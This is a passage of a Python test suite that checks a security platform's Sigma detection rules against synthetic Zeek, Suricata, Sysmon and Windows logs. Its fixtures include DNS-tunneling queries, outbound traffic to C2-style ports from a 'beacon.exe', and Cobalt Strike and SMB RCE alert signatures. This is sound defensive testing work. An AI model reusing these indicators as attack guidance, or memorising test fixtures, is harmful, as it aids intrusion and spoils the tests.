"""
AutoSOC Day 41 Calibration & Verification Suite — Batch 3 Network, DNS & Cross-Source Sigma Rules

Validates all 9 Batch 3 experimental Sigma rules (6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5001..5009)
together with the existing 31 baseline rules (total = 40 rules <= 64 max) across the real
AutoSOC pipeline:
  Source Parser / Normalizer -> DeterministicFeatureExtractor -> SigmaDetectionEngine
  -> DetectionResultPipelineService -> DJ API Catalog/DTO serializers.

Includes:
  - Strict YAML/schema/UUID/hash/bounds validation and read-only catalog compatibility checks
  - Positive, negative, boundary, missing-field, null/unset-field, and valid-variant matrices
    for all 9 Batch 3 rules across Sysmon, Zeek (TSV + JSON), Suricata, WinSec XML, and Linux Auth
  - Unified 40-rule positive coverage & cross-source/log-type isolation verification
  - Multi-source synthetic benign corporate replay corpus verifying zero unexpected matches
  - Missing telemetry dependency & strict out-of-scope boundary checks (e.g., Zeek notice)
  - Sync/async parity, metadata separation, redaction, and disabled-by-default runtime safety
"""

import asyncio
import inspect
import json
from pathlib import Path
import re
import sys
from typing import Any, Callable, Dict, List, Tuple
from uuid import uuid4

import pytest
import yaml

BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from app.core.config import Settings  # noqa: E402
from app.detection.contracts import (  # noqa: E402
    MAX_RULE_ID_LENGTH,
    SigmaRuleCatalogQueryParams,
    _DETECTOR_ID_PATTERN,
    _RULE_ID_PATTERN,
)
from app.detection.result_service import (  # noqa: E402
    DetectionResultPipelineService,
    serialize_detection_result_for_api,
    to_detection_result_dto,
)
from app.detection.results_repository import validate_detection_result_record_payloads  # noqa: E402
from app.detection.sigma_catalog import SigmaCatalogService  # noqa: E402
from app.detection.sigma_config import (  # noqa: E402
    DEFAULT_RULES_DIR,
    DEFAULT_SIGMA_MAX_RULES,
    DEFAULT_TRUSTED_ROOT,
    SigmaConfig,
)
from app.detection.sigma_engine import (  # noqa: E402
    SigmaDetectionEngine,
    sigma_result_to_detection_candidate,
)
from app.detection.sigma_factory import (  # noqa: E402
    SigmaStrictLoadError,
    create_sigma_engine_bundle,
    resolve_runtime_detection_hook,
)
from app.detection.sigma_pipeline import (  # noqa: E402
    AUTOSOC_SIGMA_FIELD_MAP,
    MAX_SIGMA_YAML_BYTES,
    SigmaUnsupportedRuleError,
    load_sigma_rules_from_directory,
    parse_sigma_rule_yaml,
)
from app.events.features import DeterministicFeatureExtractor  # noqa: E402
from app.events.ingestion_service import IngestionService  # noqa: E402
from app.events.kafka_bridge import KafkaIngestionBridge, kafka_ingestion_bridge  # noqa: E402
from app.events.models import NormalizedEvent  # noqa: E402
from app.events.normalizer import DeterministicEventNormalizer  # noqa: E402
from app.events.validation import compute_raw_hash  # noqa: E402
from tests.test_day36_detection_results_foundation import (  # noqa: E402
    InMemoryDetectionResultsSession,
)
from tests.test_day39_sigma_exec_lolbin_rules import (  # noqa: E402
    _T1059_CASES,
    _T1218_CASES,
)
from tests.test_day40_sigma_batch2_rules import (  # noqa: E402
    _DAY40_CALIBRATION_CASES,
)

_NORMALIZER = DeterministicEventNormalizer()
_EXTRACTOR = DeterministicFeatureExtractor()
_RFC4122_UUID_RE = re.compile(
    r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$"
)

_PRIOR_31_RULE_IDS = frozenset(
    {
        *(f"6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d{i}" for i in range(1001, 1006)),
        *(f"6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d{i}" for i in range(2001, 2005)),
        *(f"6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d{i}" for i in range(3001, 3013)),
        *(f"6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d{i}" for i in range(4001, 4011)),
    }
)

# rule_id -> (primary_tech, expected_severity, filename, product, category, service, target_event_types)
_DAY41_BATCH3_META: Dict[str, Tuple[str, int, str, Any, Any, Any, Tuple[str, ...]]] = {
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5001": (
        "T1071.004",
        4,
        "net_dns_tunneling_unusual_qtype_or_label.yml",
        "zeek",
        None,
        "dns",
        ("network.dns",),
    ),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5002": (
        "T1568.002",
        3,
        "net_dns_nxdomain_dga_high_entropy.yml",
        "zeek",
        None,
        "dns",
        ("network.dns",),
    ),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5003": (
        "T1571",
        4,
        "net_cross_suspicious_outbound_c2_port.yml",
        None,
        "network_connection",
        None,
        ("network.connection",),
    ),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5004": (
        "T1133",
        4,
        "net_zeek_conn_external_to_internal_admin.yml",
        "zeek",
        None,
        "conn",
        ("network.connection",),
    ),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5005": (
        "T1573.002",
        3,
        "net_zeek_ssl_weak_or_untrusted_external_tls.yml",
        "zeek",
        None,
        "ssl",
        ("network.connection",),
    ),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5006": (
        "T1105",
        4,
        "net_zeek_files_suspicious_payload_transfer.yml",
        "zeek",
        None,
        "files",
        ("file.create",),
    ),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5007": (
        "T1071",
        4,
        "ids_suricata_malware_exploit_or_allowed_payload.yml",
        "suricata",
        None,
        "alert",
        ("alert.ids", "alert.anomaly"),
    ),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5008": (
        "T1110",
        3,
        "auth_win_suspicious_logon_lockout_or_explicit_cred.yml",
        "windows",
        None,
        "security",
        ("auth.logon", "auth.logoff", "auth.failure"),
    ),
    "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5009": (
        "T1110.001",
        4,
        "auth_cross_external_priv_or_bruteforce_spray.yml",
        None,
        "authentication",
        None,
        ("auth.logon", "auth.logoff", "auth.failure"),
    ),
}


def _normalize(
    source_type: str,
    raw_payload: str,
    *,
    sensor_id: str = "sensor-day41-01",
    allow_warnings: bool = False,
) -> Dict[str, Any]:
    envelope = {
        "ingestion_id": str(uuid4()),
        "source_type": source_type,
        "sensor_id": sensor_id,
        "ingest_time": "2026-12-05T15:35:00.000Z",
        "raw_hash": compute_raw_hash(raw_payload),
        "raw_payload": raw_payload,
    }
    res = _NORMALIZER.normalize_envelope(envelope)
    assert res.event is not None, f"Failed to normalize {source_type}: {res.issues}"
    if not allow_warnings:
        assert res.normalization_status.value in ("normalized", "normalized_with_warnings")
    dumped = res.event.model_dump()
    dumped["normalization_status"] = res.normalization_status.value
    return dumped


def _zeek_tsv(path_name: str, columns: List[str], values: List[str]) -> str:
    return "\n".join(
        [
            "#separator \\x09",
            "#set_separator\t,",
            "#empty_field\t(empty)",
            "#unset_field\t-",
            f"#path\t{path_name}",
            "#fields\t" + "\t".join(columns),
            "\t".join(values),
        ]
    )


def _zeek_json(log_type: str, fields: Dict[str, Any]) -> str:
    payload: Dict[str, Any] = {"ts": 1796484900.0, "log_type": log_type}
    payload.update(fields)
    return json.dumps(payload)


def _suricata_json(fields: Dict[str, Any]) -> str:
    payload: Dict[str, Any] = {
        "timestamp": "2026-12-05T15:34:00.000Z",
        "host": "ids-sensor-01.corp.local",
    }
    payload.update(fields)
    return json.dumps(payload)


def _xml_escape(text: str) -> str:
    return (
        text.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace("'", "&apos;")
        .replace('"', "&quot;")
    )


def _sysmon_xml(
    event_id: int,
    event_data: Dict[str, str],
    *,
    computer: str = "wkst-day41.corp.local",
    record_id: int = 9200,
) -> str:
    data_xml = "".join(
        f"<Data Name='{_xml_escape(str(k))}'>{_xml_escape(str(v))}</Data>"
        for k, v in event_data.items()
    )
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Sysmon'/>"
        f"<EventID>{event_id}</EventID><EventRecordID>{record_id}</EventRecordID>"
        "<TimeCreated SystemTime='2026-12-05T15:34:00.000Z'/>"
        f"<Computer>{_xml_escape(computer)}</Computer></System>"
        f"<EventData>{data_xml}</EventData></Event>"
    )


def _sysmon_process_create_xml(
    image: str,
    command_line: str,
    *,
    parent_image: str = r"C:\Windows\explorer.exe",
) -> str:
    return _sysmon_xml(
        1,
        {
            "User": r"CORP\alice",
            "Image": image,
            "CommandLine": command_line,
            "ParentImage": parent_image,
            "ProcessId": "6120",
            "ParentProcessId": "1400",
        },
    )


def _winsec_xml(
    event_id: int,
    event_data: Dict[str, str],
    *,
    computer: str = "dc01.corp.local",
    record_id: int = 9100,
) -> str:
    data_xml = "".join(f"<Data Name='{k}'>{v}</Data>" for k, v in event_data.items())
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Security-Auditing'/>"
        f"<EventID>{event_id}</EventID><EventRecordID>{record_id}</EventRecordID>"
        "<Channel>Security</Channel>"
        "<TimeCreated SystemTime='2026-12-05T15:34:00.000Z'/>"
        f"<Computer>{computer}</Computer></System>"
        f"<EventData>{data_xml}</EventData></Event>"
    )


def _auth_syslog(line_body: str, *, host: str = "bastion-lin-01", prog: str = "sshd", pid: int = 4410) -> str:
    return f"2026-12-05T15:34:00Z {host} {prog}[{pid}]: {line_body}"


def test_day41_strict_loader_uuid_hash_metadata_bounds_and_catalog_compat(
    tmp_path: Path,
) -> None:
    report = load_sigma_rules_from_directory(
        DEFAULT_RULES_DIR,
        trusted_root=DEFAULT_TRUSTED_ROOT,
    )
    assert report.issues == ()
    assert report.loaded_count == 40
    assert report.loaded_count <= DEFAULT_SIGMA_MAX_RULES == 64
    assert len(set(report.rule_ids)) == 40

    rule_ids = set(report.rule_ids)
    assert _PRIOR_31_RULE_IDS.issubset(rule_ids)
    assert set(_DAY41_BATCH3_META.keys()).issubset(rule_ids)

    # Deterministic repeat hashing across repeated loads
    report_repeat = load_sigma_rules_from_directory(
        DEFAULT_RULES_DIR,
        trusted_root=DEFAULT_TRUSTED_ROOT,
    )
    assert [r.metadata.rule_hash for r in report.rules] == [
        r.metadata.rule_hash for r in report_repeat.rules
    ]

    # Strict loader enforcement
    strict_settings = Settings(
        _env_file=None,
        SIGMA_DETECTION_ENABLED=True,
        SIGMA_FAIL_ON_INVALID_RULES=True,
    )
    bundle = create_sigma_engine_bundle(strict_settings)
    assert bundle.enabled is True
    assert bundle.loaded_rule_count == 40
    assert bundle.issue_count == 0

    for loaded in report.rules:
        meta = loaded.metadata
        assert _RFC4122_UUID_RE.fullmatch(meta.rule_id)
        assert len(meta.rule_id) <= MAX_RULE_ID_LENGTH
        assert _RULE_ID_PATTERN.fullmatch(meta.rule_id)
        assert _DETECTOR_ID_PATTERN.fullmatch(meta.rule_id)
        assert meta.status == "experimental"
        assert 1 <= meta.severity <= 5
        assert meta.rule_hash.startswith("sha256:")
        assert meta.mitre_techniques and meta.mitre_tactics
        assert meta.source_path is not None

        raw_path = DEFAULT_RULES_DIR / meta.source_path
        raw_bytes = raw_path.read_bytes()
        assert len(raw_bytes) <= MAX_SIGMA_YAML_BYTES
        parsed_yaml = yaml.safe_load(raw_bytes.decode("utf-8"))
        assert isinstance(parsed_yaml, dict) and parsed_yaml.get("falsepositives")

    for rule_id, (tech, sev, fname, prod, cat, svc, ev_types) in _DAY41_BATCH3_META.items():
        loaded = next(r for r in report.rules if r.metadata.rule_id == rule_id)
        meta = loaded.metadata
        assert meta.source_path == fname
        assert meta.severity == sev
        assert tech in meta.mitre_techniques
        assert meta.author == "Pranjal (AutoSOC)"
        assert meta.logsource.product == prod
        assert meta.logsource.category == cat
        assert meta.logsource.service == svc
        assert meta.target_event_types == ev_types

    # Strict catalog capacity bound (max_rules=39 against 40 files)
    bounded_report = load_sigma_rules_from_directory(
        DEFAULT_RULES_DIR,
        trusted_root=DEFAULT_TRUSTED_ROOT,
        max_rules=39,
    )
    assert bounded_report.loaded_count == 39
    assert any(issue.error_type == "rule_limit_exceeded" for issue in bounded_report.issues)

    # Read-only catalog API compatibility while runtime stays disabled
    catalog_svc = SigmaCatalogService(settings_obj=Settings(_env_file=None))
    st = catalog_svc.get_status()
    assert st.status.value == "disabled"
    assert st.runtime_enabled is False
    assert st.loaded_rules_count == 40
    assert st.invalid_rules_count == 0
    assert st.http_ingestion_hook_active is False
    assert st.kafka_ingestion_hook_active is False

    cat_page = catalog_svc.list_rules(SigmaRuleCatalogQueryParams(limit=100))
    assert cat_page.total == 40
    assert cat_page.count == 40
    assert set(_DAY41_BATCH3_META.keys()).issubset({i.rule_id for i in cat_page.items})
    assert str(DEFAULT_RULES_DIR) not in json.dumps(cat_page.model_dump())

    # Duplicate UUID fails strict initialization
    dup_dir = tmp_path / "dup_batch3"
    dup_dir.mkdir()
    sample = (DEFAULT_RULES_DIR / "net_dns_tunneling_unusual_qtype_or_label.yml").read_text(
        encoding="utf-8"
    )
    (dup_dir / "a.yml").write_text(sample, encoding="utf-8")
    (dup_dir / "b.yml").write_text(sample, encoding="utf-8")
    with pytest.raises(SigmaStrictLoadError):
        create_sigma_engine_bundle(
            config=SigmaConfig(
                enabled=True,
                trusted_root=tmp_path,
                rules_dir=dup_dir,
                fail_on_invalid_rules=True,
            )
        )


def _build_batch3_calibration_matrix() -> List[
    Tuple[str, List[Tuple[str, str]], List[Tuple[str, str]]]
]:
    return [
        (
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5001",
            [
                # Positive 1: Zeek DNS TSV NULL record tunneling query
                (
                    "zeek",
                    _zeek_tsv(
                        "dns",
                        ["ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "proto", "query", "qtype_name", "rcode_name"],
                        ["1796484900.0", "ZDN5001A", "10.0.5.14", "53120", "8.8.8.8", "53", "udp", "84f1c9a2e4b8d103.c2.tunnel", "NULL", "NOERROR"],
                    ),
                ),
                # Positive 2: Zeek DNS JSON TXT short hex-encoded subdomain tunnel (below baseline 1004 len>=32 floor)
                (
                    "zeek",
                    _zeek_json(
                        "dns",
                        {
                            "uid": "ZDN5001B",
                            "id.orig_h": "10.0.5.14",
                            "id.resp_h": "8.8.4.4",
                            "id.resp_p": 53,
                            "proto": "udp",
                            "query": "4a7c9e013f5b.s1.s2.t.example",
                            "qtype_name": "TXT",
                            "rcode_name": "NOERROR",
                        },
                    ),
                ),
                # Positive 3: Zeek DNS JSON CNAME low-entropy hex tunnel (below baseline 1004 3.8 entropy floor)
                (
                    "zeek",
                    _zeek_json(
                        "dns",
                        {
                            "uid": "ZDN5001C",
                            "id.orig_h": "10.0.5.14",
                            "id.resp_h": "8.8.4.4",
                            "id.resp_p": 53,
                            "proto": "udp",
                            "query": "aaaa1111bbbb2222.s1.s2.tun.com",
                            "qtype_name": "CNAME",
                            "rcode_name": "NOERROR",
                        },
                    ),
                ),
            ],
            [
                # Negative: standard A query
                ("zeek", _zeek_json("dns", {"uid": "ZDN5001N1", "query": "outlook.office365.com", "qtype_name": "A", "rcode_name": "NOERROR"})),
                # Boundary: DMARC TXT with deep hex subdomains must stay excluded
                ("zeek", _zeek_json("dns", {"uid": "ZDN5001N2", "query": "_dmarc.4a7c9e013f5b.s1.s2.corp", "qtype_name": "TXT", "rcode_name": "NOERROR"})),
                # Boundary: PTR reverse-DNS TXT/CNAME excluded
                ("zeek", _zeek_json("dns", {"uid": "ZDN5001N3", "query": "9.8.7.6.a1b2c3d4e5.in-addr.arpa", "qtype_name": "TXT", "rcode_name": "NOERROR"})),
                # Missing optional qtype_name
                ("zeek", _zeek_json("dns", {"uid": "ZDN5001N4", "query": "short.example.com"})),
                # Null/unset TSV qtype_name (`-`)
                ("zeek", _zeek_tsv("dns", ["ts", "uid", "query", "qtype_name"], ["1796484900.0", "ZDN5001N5", "api.example.com", "-"])),
                # Unexpected-but-valid query type ('HTTPS')
                ("zeek", _zeek_json("dns", {"uid": "ZDN5001N6", "query": "a1b2c3d4e5f6g7.sub1.sub2.cdn.example", "qtype_name": "HTTPS"})),
            ],
        ),
        (
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5002",
            [
                # Positive 1: Zeek DNS TSV NXDOMAIN high-entropy DGA
                (
                    "zeek",
                    _zeek_tsv(
                        "dns",
                        ["ts", "uid", "id.orig_h", "id.resp_h", "id.resp_p", "proto", "query", "qtype_name", "rcode_name"],
                        ["1796484900.0", "ZDN5002A", "10.0.5.15", "10.0.0.2", "53", "udp", "xk9q7m2p4v8z1w3c.ru", "A", "NXDOMAIN"],
                    ),
                ),
                # Positive 2: Zeek DNS JSON NXDOMAIN consonant-heavy DGA
                (
                    "zeek",
                    _zeek_json(
                        "dns",
                        {"uid": "ZDN5002B", "query": "k7x9m2q4v8p1z3w5j6n.xyz", "qtype_name": "A", "rcode_name": "NXDOMAIN"},
                    ),
                ),
            ],
            [
                # Negative: valid NOERROR lookup
                ("zeek", _zeek_json("dns", {"uid": "ZDN5002N1", "query": "m9x2q7v4p8k1z3w5.top", "qtype_name": "A", "rcode_name": "NOERROR"})),
                # Boundary: benign human-hyphenated typo NXDOMAIN (< 3.9 entropy + hyphens)
                ("zeek", _zeek_json("dns", {"uid": "ZDN5002N2", "query": "missing-finance-report.com", "qtype_name": "A", "rcode_name": "NXDOMAIN"})),
                # Boundary: internal `.corp` NXDOMAIN excluded
                ("zeek", _zeek_json("dns", {"uid": "ZDN5002N3", "query": "xk9q7m2p4v8z1w3c.corp", "qtype_name": "A", "rcode_name": "NXDOMAIN"})),
                # Boundary: dotless Chrome probe (`tld` is None)
                ("zeek", _zeek_json("dns", {"uid": "ZDN5002N4", "query": "kjhdfgqywerabcdefg", "qtype_name": "A", "rcode_name": "NXDOMAIN"})),
                # Missing/null rcode_name
                ("zeek", _zeek_json("dns", {"uid": "ZDN5002N5", "query": "xk9q7m2p4v8z1w3c.ru", "rcode_name": None})),
            ],
        ),
        (
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5003",
            [
                # Positive 1: Zeek conn outbound to external 4444
                ("zeek", _zeek_json("conn", {"uid": "ZC5003A", "id.orig_h": "10.0.4.20", "id.orig_p": 51110, "id.resp_h": "198.51.100.44", "id.resp_p": 4444, "proto": "tcp"})),
                # Positive 2: Suricata flow outbound to external 9050 (cross-source!)
                ("suricata", _suricata_json({"event_type": "flow", "flow_id": 500302, "src_ip": "10.0.4.21", "src_port": 51111, "dest_ip": "203.0.113.90", "dest_port": 9050, "proto": "TCP"})),
                # Positive 3: Sysmon EventID 3 outbound to external 31337 (cross-source!)
                ("sysmon", _sysmon_xml(3, {"Image": r"C:\Users\Public\beacon.exe", "SourceIp": "10.0.4.22", "SourcePort": "52000", "DestinationIp": "198.51.100.77", "DestinationPort": "31337", "Protocol": "tcp"})),
            ],
            [
                # Negative: external HTTPS 443
                ("zeek", _zeek_json("conn", {"uid": "ZC5003N1", "id.orig_h": "10.0.4.20", "id.resp_h": "198.51.100.44", "id.resp_p": 443, "proto": "tcp"})),
                # Boundary: internal private destination IP on port 4444
                ("zeek", _zeek_json("conn", {"uid": "ZC5003N2", "id.orig_h": "10.0.4.20", "id.resp_h": "10.0.8.99", "id.resp_p": 4444, "proto": "tcp"})),
                # Missing destination_port / null destination_ip
                ("zeek", _zeek_json("conn", {"uid": "ZC5003N3", "id.orig_h": "10.0.4.20", "id.resp_h": "198.51.100.44", "proto": "tcp"})),
                ("suricata", _suricata_json({"event_type": "flow", "src_ip": "10.0.4.20", "dest_port": 4444, "proto": "TCP"})),
            ],
        ),
        (
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5004",
            [
                # Positive 1: Zeek conn TSV external -> internal SMB 445
                (
                    "zeek",
                    _zeek_tsv(
                        "conn",
                        ["ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "proto", "conn_state"],
                        ["1796484900.0", "ZC5004A", "198.51.100.66", "49152", "10.0.2.15", "445", "tcp", "SF"],
                    ),
                ),
                # Positive 2: Zeek conn JSON external -> internal WinRM 5985
                ("zeek", _zeek_json("conn", {"uid": "ZC5004B", "id.orig_h": "203.0.113.12", "id.orig_p": 49153, "id.resp_h": "172.16.4.10", "id.resp_p": 5985, "proto": "tcp"})),
            ],
            [
                # Negative: internal-to-internal SMB 445
                ("zeek", _zeek_json("conn", {"uid": "ZC5004N1", "id.orig_h": "10.0.2.10", "id.resp_h": "10.0.2.15", "id.resp_p": 445, "proto": "tcp"})),
                # Boundary: external-to-internal HTTPS 443
                ("zeek", _zeek_json("conn", {"uid": "ZC5004N2", "id.orig_h": "198.51.100.66", "id.resp_h": "10.0.2.15", "id.resp_p": 443, "proto": "tcp"})),
                # Boundary: internal-to-external RDP 3389 (`is_external_to_internal == False`)
                ("zeek", _zeek_json("conn", {"uid": "ZC5004N3", "id.orig_h": "10.0.2.10", "id.resp_h": "198.51.100.66", "id.resp_p": 3389, "proto": "tcp"})),
                # Isolation: Zeek ssl log with external -> internal 3389 must NOT fire conn rule
                ("zeek", _zeek_json("ssl", {"uid": "ZSSL5004N", "id.orig_h": "198.51.100.66", "id.resp_h": "10.0.2.15", "id.resp_p": 3389, "version": "TLSv13", "established": True, "validation_status": "ok"})),
                # Null/missing IP
                ("zeek", _zeek_tsv("conn", ["ts", "uid", "id.orig_h", "id.resp_h", "id.resp_p", "proto"], ["1796484900.0", "ZC5004N5", "-", "10.0.2.15", "445", "tcp"])),
            ],
        ),
        (
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5005",
            [
                # Positive 1: Zeek ssl TSV legacy TLSv10 + RC4 cipher
                (
                    "zeek",
                    _zeek_tsv(
                        "ssl",
                        ["ts", "uid", "id.orig_h", "id.resp_h", "id.resp_p", "version", "cipher", "server_name", "established", "validation_status"],
                        ["1796484900.0", "ZSSL5005A", "10.0.3.10", "198.51.100.88", "443", "TLSv10", "TLS_RSA_WITH_RC4_128_SHA", "c2.example.invalid", "T", "ok"],
                    ),
                ),
                # Positive 2: Zeek ssl JSON untrusted self-signed cert without SNI
                (
                    "zeek",
                    _zeek_json(
                        "ssl",
                        {
                            "uid": "ZSSL5005B",
                            "id.orig_h": "10.0.3.10",
                            "id.resp_h": "203.0.113.55",
                            "id.resp_p": 443,
                            "version": "TLSv12",
                            "cipher": "TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256",
                            "established": True,
                            "validation_status": "self signed certificate",
                        },
                    ),
                ),
            ],
            [
                # Negative: healthy external TLSv13 on 443 with SNI
                ("zeek", _zeek_json("ssl", {"uid": "ZSSL5005N1", "id.orig_h": "10.0.3.10", "id.resp_h": "198.51.100.88", "id.resp_p": 443, "version": "TLSv13", "cipher": "TLS_AES_256_GCM_SHA384", "server_name": "api.github.com", "established": True, "validation_status": "ok"})),
                # Boundary: internal self-signed TLS (dst_ip_private: true)
                ("zeek", _zeek_json("ssl", {"uid": "ZSSL5005N2", "id.orig_h": "10.0.3.10", "id.resp_h": "10.0.1.50", "id.resp_p": 8443, "version": "TLSv10", "established": True, "validation_status": "self signed certificate"})),
                # Boundary: unestablished handshake (`established: false`)
                ("zeek", _zeek_json("ssl", {"uid": "ZSSL5005N3", "id.orig_h": "10.0.3.10", "id.resp_h": "198.51.100.88", "id.resp_p": 443, "version": "TLSv10", "established": False})),
                # Missing/null fields
                ("zeek", _zeek_json("ssl", {"uid": "ZSSL5005N4", "id.orig_h": "10.0.3.10", "id.resp_h": "198.51.100.88", "id.resp_p": 443, "server_name": "docs.python.org"})),
            ],
        ),
        (
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5006",
            [
                # Positive 1: Zeek files TSV HTTP PE binary transfer
                (
                    "zeek",
                    _zeek_tsv(
                        "files",
                        ["ts", "fuid", "source", "mime_type", "filename", "total_bytes", "sha256"],
                        ["1796484900.0", "ZF5006A", "HTTP", "application/x-dosexec", "payload.exe", "4096", "b" * 64],
                    ),
                ),
                # Positive 2: Zeek files JSON SMB .ps1 script using seen_bytes (missing total_bytes)
                (
                    "zeek",
                    _zeek_json(
                        "files",
                        {"fuid": "ZF5006B", "source": "SMB", "mime_type": "text/plain", "filename": "lateral.ps1", "seen_bytes": 512},
                    ),
                ),
            ],
            [
                # Negative: ordinary PDF download
                ("zeek", _zeek_json("files", {"fuid": "ZF5006N1", "source": "HTTP", "mime_type": "application/pdf", "filename": "handbook.pdf", "total_bytes": 25000})),
                # Boundary: signed MSI installer excluded unless TI-flagged
                ("zeek", _zeek_json("files", {"fuid": "ZF5006N2", "source": "HTTP", "mime_type": "application/x-msi", "filename": "agent.msi", "total_bytes": 12000})),
                # Boundary: zero-byte transfer
                ("zeek", _zeek_json("files", {"fuid": "ZF5006N3", "source": "HTTP", "mime_type": "application/x-dosexec", "filename": "empty.exe", "total_bytes": 0, "seen_bytes": 0})),
                # Missing/unexpected valid MIME
                ("zeek", _zeek_json("files", {"fuid": "ZF5006N4", "source": "HTTP", "mime_type": "application/x-custom-telemetry", "total_bytes": 500})),
            ],
        ),
        (
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5007",
            [
                # Positive 1: Suricata priority 1 Trojan alert
                (
                    "suricata",
                    _suricata_json(
                        {
                            "event_type": "alert",
                            "flow_id": 500701,
                            "src_ip": "10.0.4.20",
                            "dest_ip": "198.51.100.77",
                            "dest_port": 443,
                            "proto": "TCP",
                            "alert": {"severity": 1, "action": "blocked", "signature_id": 2031001, "signature": "ET MALWARE CobaltStrike Beacon", "category": "A Network Trojan was Detected"},
                        }
                    ),
                ),
                # Positive 2: Suricata priority 2 Exploit signature
                (
                    "suricata",
                    _suricata_json(
                        {
                            "event_type": "alert",
                            "flow_id": 500702,
                            "src_ip": "198.51.100.77",
                            "dest_ip": "10.0.4.20",
                            "dest_port": 445,
                            "proto": "TCP",
                            "alert": {"severity": 2, "action": "blocked", "signature_id": 2031002, "signature": "ET EXPLOIT SMBv3 Compression RCE", "category": "Attempted Administrator Privilege Gain"},
                        }
                    ),
                ),
                # Positive 3: Allowed external-to-internal priority 3 Web Application Attack
                (
                    "suricata",
                    _suricata_json(
                        {
                            "event_type": "alert",
                            "flow_id": 500703,
                            "src_ip": "198.51.100.99",
                            "dest_ip": "10.0.2.50",
                            "dest_port": 443,
                            "proto": "TCP",
                            "alert": {"severity": 3, "action": "allowed", "signature_id": 2032001, "signature": "ET WEB_SERVER Web Application Attack SQL Injection", "category": "Web Application Attack"},
                        }
                    ),
                ),
                # Positive 4: Allowed alert with unblocked `.exe` fileinfo payload
                (
                    "suricata",
                    _suricata_json(
                        {
                            "event_type": "alert",
                            "flow_id": 500704,
                            "src_ip": "198.51.100.99",
                            "dest_ip": "10.0.2.51",
                            "dest_port": 80,
                            "proto": "TCP",
                            "alert": {"severity": 3, "action": "allowed", "signature": "HTTP Executable Download Observed", "category": "Misc activity"},
                            "fileinfo": {"filename": "/stage/update.exe"},
                        }
                    ),
                ),
            ],
            [
                # Negative: noisy ET INFO low priority
                ("suricata", _suricata_json({"event_type": "alert", "src_ip": "10.0.4.20", "dest_ip": "198.51.100.77", "alert": {"severity": 3, "action": "allowed", "signature": "ET INFO Query to .corp", "category": "Misc activity"}})),
                # Boundary: SURICATA STREAM excluded even at severity 2
                ("suricata", _suricata_json({"event_type": "alert", "src_ip": "10.0.4.20", "dest_ip": "198.51.100.77", "alert": {"severity": 2, "signature": "SURICATA STREAM reassembly gap", "category": "Generic Protocol Command Decode"}})),
                # Boundary: severity 3 Trojan excluded without allowed web-exploit/binary payload
                ("suricata", _suricata_json({"event_type": "alert", "src_ip": "10.0.4.20", "dest_ip": "198.51.100.77", "alert": {"severity": 3, "signature": "Custom Watchlist", "category": "A Network Trojan was Detected"}})),
                # Boundary: blocked priority 3 Web Attack (`action: blocked`)
                ("suricata", _suricata_json({"event_type": "alert", "src_ip": "198.51.100.99", "dest_ip": "10.0.2.50", "alert": {"severity": 3, "action": "blocked", "signature": "ET WEB_SERVER Web Application Attack SQL Injection"}})),
                # Boundary: internal-to-internal web scan (`is_external_to_internal: false`)
                ("suricata", _suricata_json({"event_type": "alert", "src_ip": "10.0.2.10", "dest_ip": "10.0.2.50", "alert": {"severity": 3, "action": "allowed", "signature": "Web Application Attack"}})),
                # Boundary: benign allowed `.pdf` alert
                ("suricata", _suricata_json({"event_type": "alert", "src_ip": "198.51.100.99", "dest_ip": "10.0.2.51", "alert": {"severity": 3, "action": "allowed", "signature": "File Observed"}, "fileinfo": {"filename": "/docs/manual.pdf"}})),
                # Missing/null alert fields or non-alert flow
                ("suricata", _suricata_json({"event_type": "alert", "src_ip": "10.0.4.20", "dest_ip": "198.51.100.77", "alert": {}})),
                ("suricata", _suricata_json({"event_type": "flow", "src_ip": "10.0.4.20", "dest_ip": "198.51.100.77"})),
            ],
        ),
        (
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5008",
            [
                # Positive 1: 4625 Account Lockout SubStatus 0xc0000234
                ("windows_event_log", _winsec_xml(4625, {"TargetUserName": "alice", "LogonType": "3", "Status": "0xc0000234", "SubStatus": "0xc0000234", "IpAddress": "10.0.5.10", "WorkstationName": "WKST-09"})),
                # Positive 2: 4648 explicit credentials via runas.exe (human subject)
                ("windows_event_log", _winsec_xml(4648, {"SubjectUserName": "bob", "TargetUserName": "svc_deploy", "TargetServerName": "app01.corp.local", "ProcessName": r"C:\Windows\System32\runas.exe", "IpAddress": "10.0.5.11"})),
                # Positive 3: 4624 external RDP LogonType 10 for standard user
                ("windows_event_log", _winsec_xml(4624, {"TargetUserName": "contractor1", "LogonType": "10", "IpAddress": "203.0.113.88"})),
            ],
            [
